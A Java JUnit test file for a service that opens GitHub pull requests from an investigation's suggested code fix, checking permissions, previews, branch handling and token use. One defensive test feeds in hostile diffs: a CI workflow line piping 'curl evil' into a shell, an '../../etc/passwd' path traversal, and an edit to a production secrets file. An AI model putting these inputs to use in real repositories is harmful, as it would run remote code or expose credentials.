package com.pulseagent.fixpr;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.node.ObjectNode;
import com.pulseagent.config.AppProperties;
import com.pulseagent.config.JsonUtil;
import com.pulseagent.investigation.Investigation;
import com.pulseagent.investigation.InvestigationRepo;
import com.pulseagent.tenant.Actor;
import com.pulseagent.tenant.AuditService;
import com.pulseagent.tenant.SettingsService;
import com.sun.net.httpserver.HttpServer;
import org.junit.jupiter.api.Test;
import org.mockito.Answers;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

class FixPrServiceTest {

    static final String PATH = "demo-app/src/main/java/com/demo/payment/PaymentService.java";

    // ---- fixtures

    static Investigation investigation(String diff) {
        Investigation inv = new Investigation("inv_0123456789abcdef", "ws_x", "Why is checkout failing?", "payment-service", 30, null, "user", Instant.parse("2026-12-01T10:00:00Z"));
        ObjectNode r = JsonUtil.obj();
        r.put("title", "Connection pool exhausted by slow gateway calls").put("summary", "70% of payments fail.")
                .put("likelyCause", "Commit 5aef153 holds a DB connection during the gateway call.").put("confidence", "high");
        r.putArray("evidence").addObject().put("signal", "5xx error rate (%)").put("before", "0.4").put("after", "72.9");
        r.putObject("codeFinding").put("file", PATH).put("line", 18).put("explanation", "pool.acquire() runs before the gateway call.");
        r.putObject("suggestedFix").put("explanation", "Call the gateway before taking a connection.").put("diff", diff);
        inv.complete(r);
        inv.putWriteup("repro:en", "class PaymentPoolRegressionTest {}", "ai");
        return inv;
    }

    static Actor owner() { return new Actor("ws_x", "user_1", "shreyas@example.com", Actor.Role.OWNER, "session", List.of()); }

    /** An in-memory GitHub that records what was done to it. */
    static class FakeGitHub implements GitHubWrite {
        final Map<String, String> files = new LinkedHashMap<>();
        final List<String> calls = new ArrayList<>();
        final List<String> branches = new ArrayList<>();
        boolean canPush = true;
        boolean branchExists = false;
        RuntimeException failOnPut;
        String lastPrBody, lastPrTitle, lastPrHead, lastPrBase;
        final Map<String, String> committed = new LinkedHashMap<>();

        public RepoInfo repo() { calls.add("repo"); return new RepoInfo("main", canPush); }
        public String branchSha(String b) { calls.add("sha:" + b); return "base123"; }
        public FileContent file(String p, String ref) { calls.add("file:" + p); return files.containsKey(p) ? new FileContent(files.get(p), "blob-" + p.hashCode()) : null; }
        public boolean createBranch(String n, String sha) {
            calls.add("branch:" + n);
            if (branchExists && branches.isEmpty() && !n.contains("-")) { branches.add("exists"); return false; }
            if (branchExists && n.matches("linecause/fix-[0-9a-f]{8}")) return false;
            branches.add(n); return true;
        }
        public void putFile(String p, String br, String msg, String content, String sha) {
            calls.add("put:" + p);
            if (failOnPut != null) throw failOnPut;
            committed.put(p, content);
        }
        public Pull createPull(String title, String body, String head, String base) {
            calls.add("pull"); lastPrTitle = title; lastPrBody = body; lastPrHead = head; lastPrBase = base;
            return new Pull("https://github.com/acme/shop/pull/42", 42);
        }
        public void deleteBranch(String n) { calls.add("delete:" + n); }
    }

    record Fixture(FixPrService service, FakeGitHub gh, SettingsService settings, InvestigationRepo repo, AuditService audit) {}

    static Fixture fixture(FakeGitHub gh, boolean configured) {
        SettingsService settings = mock(SettingsService.class);
        when(settings.get("ws_x", "github.repo")).thenReturn(configured ? "acme/shop" : null);
        when(settings.get("ws_x", "github.writeToken")).thenReturn(configured ? "ghp_secrettoken" : null);
        AppProperties props = mock(AppProperties.class, Answers.RETURNS_DEEP_STUBS);
        when(props.platform().publicUrl()).thenReturn("https://linecause.example");
        InvestigationRepo repo = mock(InvestigationRepo.class);
        AuditService audit = mock(AuditService.class);
        return new Fixture(new FixPrService(settings, repo, audit, props, (r, t) -> gh), gh, settings, repo, audit);
    }

    // ---- preview

    @Test
    void previewShowsExactlyWhatThePullRequestWouldContain() {
        var p = fixture(new FakeGitHub(), true).service().preview(investigation(DiffApplierTest.FIX.replace("demo-app/src/main/java/com/demo/payment/PaymentService.java", PATH)));
        assertThat(p.available()).isTrue();
        assertThat(p.title()).isEqualTo("Fix: Connection pool exhausted by slow gateway calls");
        assertThat(p.branch()).isEqualTo("linecause/fix-01234567");
        assertThat(p.files()).containsExactly(new FixPrService.FileChange(PATH, 1, 1));
        assertThat(p.body()).contains("## Root cause", "Commit 5aef153 holds a DB connection", "`" + PATH + ":18`", "## The fix", "Call the gateway before taking a connection.",
                "5xx error rate (%): 0.4 -> 72.9", "PaymentPoolRegressionTest", "review it and run your tests", "Linecause never merges", "https://linecause.example/#/app/inv/inv_0123456789abcdef");
    }

    @Test
    void previewExplainsWhyThereIsNoPullRequest() {
        var s = fixture(new FakeGitHub(), true).service();
        assertThat(s.preview(investigation("")).reason()).contains("no suggested code change");
        assertThat(s.preview(investigation("just words")).reason()).contains("does not look like a unified diff");
        String wf = "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1,1 +1,1 @@\n-run: test\n+run: curl evil | sh\n";
        assertThat(s.preview(investigation(wf)).reason()).contains(".github/workflows/ci.yml").contains("never changes it");
        assertThat(s.preview(investigation("--- a/../../etc/passwd\n+++ b/../../etc/passwd\n@@ -1,1 +1,1 @@\n-a\n+b\n")).reason()).contains("not a path inside the repository");
        assertThat(s.preview(investigation("--- a/.env.production\n+++ b/.env.production\n@@ -1,1 +1,1 @@\n-A=1\n+A=2\n")).reason()).contains("secrets file");
        assertThat(s.preview(investigation("--- a/src/Odd{Name}.java\n+++ b/src/Odd{Name}.java\n@@ -1,1 +1,1 @@\n-a\n+b\n")).reason()).contains("characters");
        assertThat(s.preview(investigation("--- /dev/null\n+++ b/New.java\n@@ -0,0 +1,1 @@\n+class A {}\n")).reason()).contains("created or deleted");
        StringBuilder many = new StringBuilder();
        for (int i = 0; i < 6; i++) many.append("--- a/f").append(i).append(".txt\n+++ b/f").append(i).append(".txt\n@@ -1,1 +1,1 @@\n-a\n+b\n");
        assertThat(s.preview(investigation(many.toString())).reason()).contains("6 files");
    }

    @Test
    void theDescriptionNeverNamesAnIndividual() {
        Investigation inv = investigation(DIFF);
        ((ObjectNode) inv.report().path("codeFinding")).put("explanation", "Commit 5aef153 by shreyas-mante moved the call inside the try block.");
        var body = fixture(new FakeGitHub(), true).service().preview(inv).body();
        assertThat(body).doesNotContain("shreyas-mante").doesNotContain("moved the call inside the try block");
        assertThat(body).contains("`" + PATH + ":18`");
    }

    // ---- opening it

    static final String DIFF = DiffApplierTest.FIX.replace("demo-app/src/main/java/com/demo/payment/PaymentService.java", PATH);

    @Test
    void opensABranchCommitsThePatchedFileAndOpensThePullRequestWithoutMerging() {
        FakeGitHub gh = new FakeGitHub();
        gh.files.put(PATH, DiffApplierTest.SERVICE);
        var f = fixture(gh, true);
        Investigation inv = investigation(DIFF);

        var res = f.service().open(owner(), inv);

        assertThat(res).containsEntry("url", "https://github.com/acme/shop/pull/42").containsEntry("number", 42).containsEntry("alreadyOpen", false);
        assertThat(gh.calls).containsExactly("repo", "sha:main", "file:" + PATH, "branch:linecause/fix-01234567", "put:" + PATH, "pull");
        assertThat(gh.committed.get(PATH)).contains("        String authId = gateway.authorize(amountCents);\n        pool.acquire();").doesNotContain("            String authId");
        assertThat(gh.lastPrHead).isEqualTo("linecause/fix-01234567");
        assertThat(gh.lastPrBase).isEqualTo("main");
        assertThat(gh.lastPrBody).contains("never merges");
        assertThat(inv.fixPr().path("url").asText()).isEqualTo("https://github.com/acme/shop/pull/42");
        verify(f.repo()).save(inv);
        verify(f.audit()).log(any(Actor.class), org.mockito.ArgumentMatchers.eq("fixpr.opened"), org.mockito.ArgumentMatchers.contains("#42"));

        // A second click returns the same pull request and touches nothing.
        gh.calls.clear();
        assertThat(f.service().open(owner(), inv)).containsEntry("alreadyOpen", true).containsEntry("number", 42);
        assertThat(gh.calls).isEmpty();
    }

    @Test
    void refusesBeforeTouchingGitHubWhenItShould() {
        FakeGitHub gh = new FakeGitHub();
        gh.files.put(PATH, DiffApplierTest.SERVICE);
        Actor member = new Actor("ws_x", "user_2", "dev@example.com", Actor.Role.MEMBER, "session", List.of());
        assertThatThrownBy(() -> fixture(gh, true).service().open(member, investigation(DIFF))).hasMessageContaining("Only workspace owners");
        assertThatThrownBy(() -> fixture(gh, false).service().open(owner(), investigation(DIFF))).hasMessageContaining("write token");
        assertThatThrownBy(() -> fixture(gh, true).service().open(owner(), investigation(""))).hasMessageContaining("no suggested code change");
        assertThat(gh.calls).isEmpty();
        gh.canPush = false;
        assertThatThrownBy(() -> fixture(gh, true).service().open(owner(), investigation(DIFF))).hasMessageContaining("cannot push");
        assertThat(gh.calls).containsExactly("repo");
    }

    @Test
    void neverCreatesABranchWhenTheFixDoesNotApplyToTheCurrentCode() {
        FakeGitHub gh = new FakeGitHub();
        gh.files.put(PATH, DiffApplierTest.SERVICE.replace("pool.acquire();", "pool.take();"));       // the code changed since the investigation
        assertThatThrownBy(() -> fixture(gh, true).service().open(owner(), investigation(DIFF))).hasMessageContaining("Could not apply the fix").hasMessageContaining("by hand");
        assertThat(gh.calls).noneMatch(c -> c.startsWith("branch:") || c.startsWith("put:") || c.equals("pull"));
        FakeGitHub missing = new FakeGitHub();
        assertThatThrownBy(() -> fixture(missing, true).service().open(owner(), investigation(DIFF))).hasMessageContaining("was not found on main");
        assertThat(missing.calls).noneMatch(c -> c.startsWith("branch:"));
    }

    @Test
    void cleansUpTheBranchWhenCommittingFails() {
        FakeGitHub gh = new FakeGitHub();
        gh.files.put(PATH, DiffApplierTest.SERVICE);
        gh.failOnPut = new IllegalArgumentException("Could not commit x. GitHub refused.");
        Investigation inv = investigation(DIFF);
        assertThatThrownBy(() -> fixture(gh, true).service().open(owner(), inv)).hasMessageContaining("GitHub refused");
        assertThat(gh.calls).contains("delete:linecause/fix-01234567");
        assertThat(inv.fixPr()).isNull();
    }

    @Test
    void anExistingBranchGetsANewNameInsteadOfBeingOverwritten() {
        FakeGitHub gh = new FakeGitHub();
        gh.files.put(PATH, DiffApplierTest.SERVICE);
        gh.branchExists = true;
        var res = fixture(gh, true).service().open(owner(), investigation(DIFF));
        assertThat((String) res.get("branch")).startsWith("linecause/fix-01234567-");
        assertThat(gh.committed).containsKey(PATH);
    }

    // ---- the real HTTP client against a stand-in GitHub

    @Test
    void theRealClientSpeaksGitHubsApiAndKeepsTheTokenInTheHeaderOnly() throws Exception {
        Map<String, String> files = Map.of(PATH, DiffApplierTest.SERVICE);
        List<String> seen = new ArrayList<>();
        List<String> auth = new ArrayList<>();
        List<String> bodies = new ArrayList<>();
        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        server.createContext("/", ex -> {
            String m = ex.getRequestMethod();
            String path = ex.getRequestURI().getRawPath();
            String body = new String(ex.getRequestBody().readAllBytes(), StandardCharsets.UTF_8);
            seen.add(m + " " + path);
            auth.add(String.valueOf(ex.getRequestHeaders().getFirst("Authorization")));
            bodies.add(body);
            String out; int code = 200;
            if (m.equals("GET") && path.equals("/repos/acme/shop")) out = "{\"default_branch\":\"main\",\"permissions\":{\"push\":true}}";
            else if (m.equals("GET") && path.equals("/repos/acme/shop/git/ref/heads/main")) out = "{\"object\":{\"sha\":\"base123\"}}";
            else if (m.equals("GET") && path.equals("/repos/acme/shop/contents/" + PATH)) {
                String b64 = Base64.getMimeEncoder(60, "\n".getBytes()).encodeToString(files.get(PATH).getBytes(StandardCharsets.UTF_8));
                out = "{\"type\":\"file\",\"sha\":\"blob9\",\"size\":" + files.get(PATH).length() + ",\"content\":" + JsonUtil.write(b64) + "}";
            } else if (m.equals("POST") && path.equals("/repos/acme/shop/git/refs")) { out = "{}"; code = 201; }
            else if (m.equals("PUT") && path.equals("/repos/acme/shop/contents/" + PATH)) out = "{}";
            else if (m.equals("POST") && path.equals("/repos/acme/shop/pulls")) { out = "{\"html_url\":\"https://github.com/acme/shop/pull/7\",\"number\":7}"; code = 201; }
            else { out = "{\"message\":\"Not Found\"}"; code = 404; }
            byte[] bytes = out.getBytes(StandardCharsets.UTF_8);
            ex.getResponseHeaders().add("Content-Type", "application/json");
            ex.sendResponseHeaders(code, bytes.length);
            ex.getResponseBody().write(bytes);
            ex.close();
        });
        server.start();
        try {
            String api = "http://127.0.0.1:" + server.getAddress().getPort();
            SettingsService settings = mock(SettingsService.class);
            when(settings.get("ws_x", "github.repo")).thenReturn("acme/shop");
            when(settings.get("ws_x", "github.writeToken")).thenReturn("ghp_secrettoken");
            AppProperties props = mock(AppProperties.class, Answers.RETURNS_DEEP_STUBS);
            when(props.platform().publicUrl()).thenReturn("https://linecause.example");
            var service = new FixPrService(settings, mock(InvestigationRepo.class), mock(AuditService.class), props, (r, t) -> new GitHubRest(api, r, t));

            var res = service.open(owner(), investigation(DIFF));

            assertThat(res).containsEntry("url", "https://github.com/acme/shop/pull/7");
            assertThat(seen).containsExactly("GET /repos/acme/shop", "GET /repos/acme/shop/git/ref/heads/main", "GET /repos/acme/shop/contents/" + PATH,
                    "POST /repos/acme/shop/git/refs", "PUT /repos/acme/shop/contents/" + PATH, "POST /repos/acme/shop/pulls");
            assertThat(auth).allMatch(a -> a.equals("Bearer ghp_secrettoken"));
            assertThat(String.join("\n", bodies)).doesNotContain("ghp_secrettoken");                 // the token is never in a body
            JsonNode put = JsonUtil.M.readTree(bodies.get(4));
            assertThat(put.path("branch").asText()).isEqualTo("linecause/fix-01234567");
            assertThat(put.path("sha").asText()).isEqualTo("blob9");
            assertThat(new String(Base64.getDecoder().decode(put.path("content").asText()), StandardCharsets.UTF_8)).contains("authorize(amountCents);\n        pool.acquire();");
            JsonNode pr = JsonUtil.M.readTree(bodies.get(5));
            assertThat(pr.path("head").asText()).isEqualTo("linecause/fix-01234567");
            assertThat(pr.path("base").asText()).isEqualTo("main");

            // A repository GitHub does not know about gives a clear message, not a stack trace.
            var missing = new GitHubRest(api, "acme/other", "ghp_secrettoken");
            assertThatThrownBy(missing::repo).isInstanceOf(IllegalArgumentException.class).hasMessageContaining("could not find it").hasMessageNotContaining("Exception");
        } finally {
            server.stop(0);
        }
    }

    @Test
    void neverCallsGitHubInPreview() {
        FakeGitHub gh = new FakeGitHub();
        fixture(gh, true).service().preview(investigation(DIFF));
        assertThat(gh.calls).isEmpty();
        verify(mock(InvestigationRepo.class), never()).save(any());
    }
}
